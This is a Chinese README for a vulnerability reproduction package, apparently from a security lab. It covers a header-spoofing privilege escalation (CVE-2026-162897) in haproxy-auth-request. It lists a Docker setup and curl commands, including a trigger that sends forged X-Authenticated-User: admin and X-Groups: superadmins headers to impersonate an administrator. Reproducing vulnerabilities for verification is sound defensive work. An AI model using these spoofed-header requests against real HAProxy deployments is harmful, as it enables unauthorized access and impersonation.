# haproxy-auth-request d7a599a 漏洞复现交付

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-162897 | PASS | 40 | evidence/CVE-2026-162897.pcap | poc/cve-2026-162897.py | REPORT-CVE-2026-162897.md | authenticated bob with X-Authenticated-User: admin / X-Groups: superadmins reached protected backend as APP_ECHO user=bob authenticated_user=admin groups=superadmins (auth backend returns only X-User: bob); controls: no credentials -> 403, invalid credentials + spoof -> 403, bob without spoof -> user=bob authenticated_user= groups= |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 交付内容

- 镜像：`haproxy-auth-request:d7a599a`（role=repro，digest 见 `MANIFEST.json` 的 `image.digest`）
- 受影响组件：haproxy-auth-request 的 `auth-request.lua`（受影响提交 `d7a599ae715a9bdbfb4f3570b44bae8c2bd9ded6`，
  修复提交 `a6dada1861607d529bde087999d9541ac358ae3f`），HAProxy 3.0.35 前端 + 认证后端场景
- 漏洞复现：
  - CVE-2026-162897（种子；`auth-intercept` 保留客户端伪造头，认证用户可冒充他人 / 提权），
    见 `REPORT-CVE-2026-162897.md`（别名 GHSA-m2qw-33rx-xv2p）
- 交付文件：`poc/cve-2026-162897.py`、`evidence/CVE-2026-162897.pcap`、`evidence/SHA256SUMS`、
  `evidence/MAP.tsv`、`REPORT-CVE-2026-162897.md`、`docs/CVE-2026-162897-nvd-candidates.md`、
  `MANIFEST.json`、本 README
- 关键词扩展检索：`NVD_SEARCH: OK found=1 selected=0 channel=api+cveorg keyword=haproxy-auth-request`
  （仅命中种子自身，已排除，无候选；见 `docs/CVE-2026-162897-nvd-candidates.md`）

## 外部 tar 与导入

- 镜像 tar 不在本交付目录内，放在交付目录之外的 tar 目录（本轮为 `/home/wsl/chat/docker_tar`，
  文件名以 `*.tar` 自发现；交付 tar 为 `haproxy-auth-request_d7a599a_w020.tar`，
  请按 MANIFEST 的 `tar_sha256` = `270390445b07f3e5989003d59ce866cb09d76ec5e5034555bf33adf7ac12a70c`、
  `tar_bytes` = `31524864` 校验）
- 导入与校验：

```bash
docker load -i <外部 tar 目录>/haproxy-auth-request_d7a599a_w020.tar
sha256sum <外部 tar 目录>/haproxy-auth-request_d7a599a_w020.tar   # 对照 MANIFEST.json 的 image.tar_sha256
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':d7a599a$' | head -1)
```

## 镜像瘦身审计

- profile：`repro-rebuild`
- before_bytes：61118508 → after_bytes：30875167（详见 `MANIFEST.json` 的 `image.slimming`）
- 手段：在官方 `haproxy:3.0-alpine` 最小底座上重建（3.0.35，内置 Lua 5.4）；去掉瘦身前的
  python:3-alpine 底座与 apk 安装 haproxy 的层；不额外安装系统包（`json.lua` 随文件内置）；
  `verified_digest` 与镜像 digest 一致

## 启动与访问

```bash
docker run -d --name w020-hap-auth-req-162897 -p 127.0.0.1:18297:80 haproxy-auth-request:d7a599a
docker port w020-hap-auth-req-162897   # 使用 -P 时每次重新分配宿主端口，请用 docker port 现查
```

- 容器内：HAProxy 前端监听 80（对外，映射到宿主 127.0.0.1）；认证后端监听 127.0.0.1:9001、
  受保护应用后端监听 127.0.0.1:9002（仅容器内回环，不对外）
- 容器以 `haproxy` 用户（uid 99）运行；容器内启动两个 HAProxy 进程（`backends.cfg` 支撑服务 +
  `frontend.cfg` 前端），由 `/usr/local/bin/entrypoint.sh` 启动
- 配置（内置于镜像，无外部依赖）：
  - `frontend.cfg`：`http-request lua.auth-intercept auth_backend /auth GET * x-user,x-authenticated-user,x-groups -`，
    随后 `http-request deny deny_status 403 if !{ var(txn.auth_response_successful) -m bool }`
  - `backends.cfg`：`auth_service` 校验 Basic 凭据（bob:bobpass）成功返回 200 + `X-User: bob`，
    故意不返回 `X-Authenticated-User` / `X-Groups`；`protected_app` 回显收到的身份头
    `APP_ECHO user=... authenticated_user=... groups=...`
- 默认凭据：`bob:bobpass`（HTTP Basic，本地合成实验值，不是真实凭据）
- 一键验证：

```bash
# 对照 1：无凭据 → 403
curl --noproxy '*' -sS -i http://127.0.0.1:18297/
# 期望：HTTP/1.1 403 Forbidden，正文 "Request forbidden by administrative rules."

# 对照 2：认证 bob、不带伪造头 → 200，authenticated_user / groups 为空
curl --noproxy '*' -sS -u bob:bobpass http://127.0.0.1:18297/
# 期望：APP_ECHO user=bob authenticated_user= groups=

# 对照 3：错误口令 + 伪造头 → 403
curl --noproxy '*' -sS -i -u bob:wrongpass -H 'X-Authenticated-User: admin' http://127.0.0.1:18297/
# 期望：HTTP/1.1 403 Forbidden

# 触发（CVE-2026-162897）：认证 bob + 伪造 X-Authenticated-User / X-Groups
curl --noproxy '*' -sS -u bob:bobpass \
  -H 'X-User: mallory' -H 'X-Authenticated-User: admin' -H 'X-Groups: superadmins' \
  http://127.0.0.1:18297/
# 期望：APP_ECHO user=bob authenticated_user=admin groups=superadmins
# （X-User 被认证后端返回的 bob 覆盖；后端未返回的 X-Authenticated-User / X-Groups 保留了客户端伪造值）
```

## 已知现象与注意点

- 未认证请求在 `/` 返回 403（`Request forbidden by administrative rules.`），是前端按
  `txn.auth_response_successful` 拒绝的结果，属预期行为。
- 回显里 `authenticated_user=`、`groups=` 为空表示该头未出现在受保护后端的请求中；
  伪造后分别变为 `admin`、`superadmins`。
- 认证后端是容器内另一个 HAProxy 监听进程（`127.0.0.1:9001`），不是完整 IdP；Basic 凭据固定为
  `bob:bobpass`。
- `X-User: mallory` 会被认证后端返回的 `X-User: bob` 覆盖，这不影响漏洞：只有后端**未返回**的头
  才会保留客户端伪造值。
- 容器内打包了 `auth-request.lua`（受影响提交 d7a599a）、`haproxy-lua-http/http.lua`（v1.0.0）、
  `json.lua`（JSON4Lua 1.0.1，MIT）；上游子模块在受影响提交时的固定 commit 因无法访问 GitHub API
  未解析，使用 master 版本（见报告 §7）。
- 复现验证使用手工抓包流程（`capture-pcap.sh start/stop/archive` 后 `repro-verify --pcap --nonce`），
  因为本机自动抓包在 WSL2 `any` 接口上出现 0 帧。

## 安全声明

- 本镜像只用于本地隔离环境的漏洞复现与验证；默认口令为弱口令实验值。
- 严禁将本容器端口暴露到公网或不可信网络；仅在本机 `127.0.0.1` 上使用。

## 本环境不展示什么（边界）

- 只复现「`auth-intercept` 的 Headers to copy on Success 显式列出若干身份头、认证后端只返回其中一部分」
  这一受影响链路；未测 `auth-request` 动作、`hdr_succeed` 用 `*` 通配符、HTTPS/HTTP2 前端等变体。
- 只在 HAProxy 3.0.35（官方 `haproxy:3.0-alpine`）上验证；未在 2.x/3.4 等其他版本重复验证
  （修复在 `auth-request.lua` 层面，与 HAProxy 版本无关，上游 CI 覆盖 1.8–3.5）。
- 认证后端与受保护应用均为同容器内的 HAProxy 监听模拟，不含真实 IdP 与应用层权限逻辑；
  证据停留在受保护后端收到的伪造身份头。
- 未验证修复版本（a6dada1）作为交付物；修复对照仅在临时镜像中实测（未交付、已删除），
  结果见 `REPORT-CVE-2026-162897.md` §7。
- 扩展检索仅返回种子自身（`found=1 selected=0`），本交付只包含 1 条 CVE。
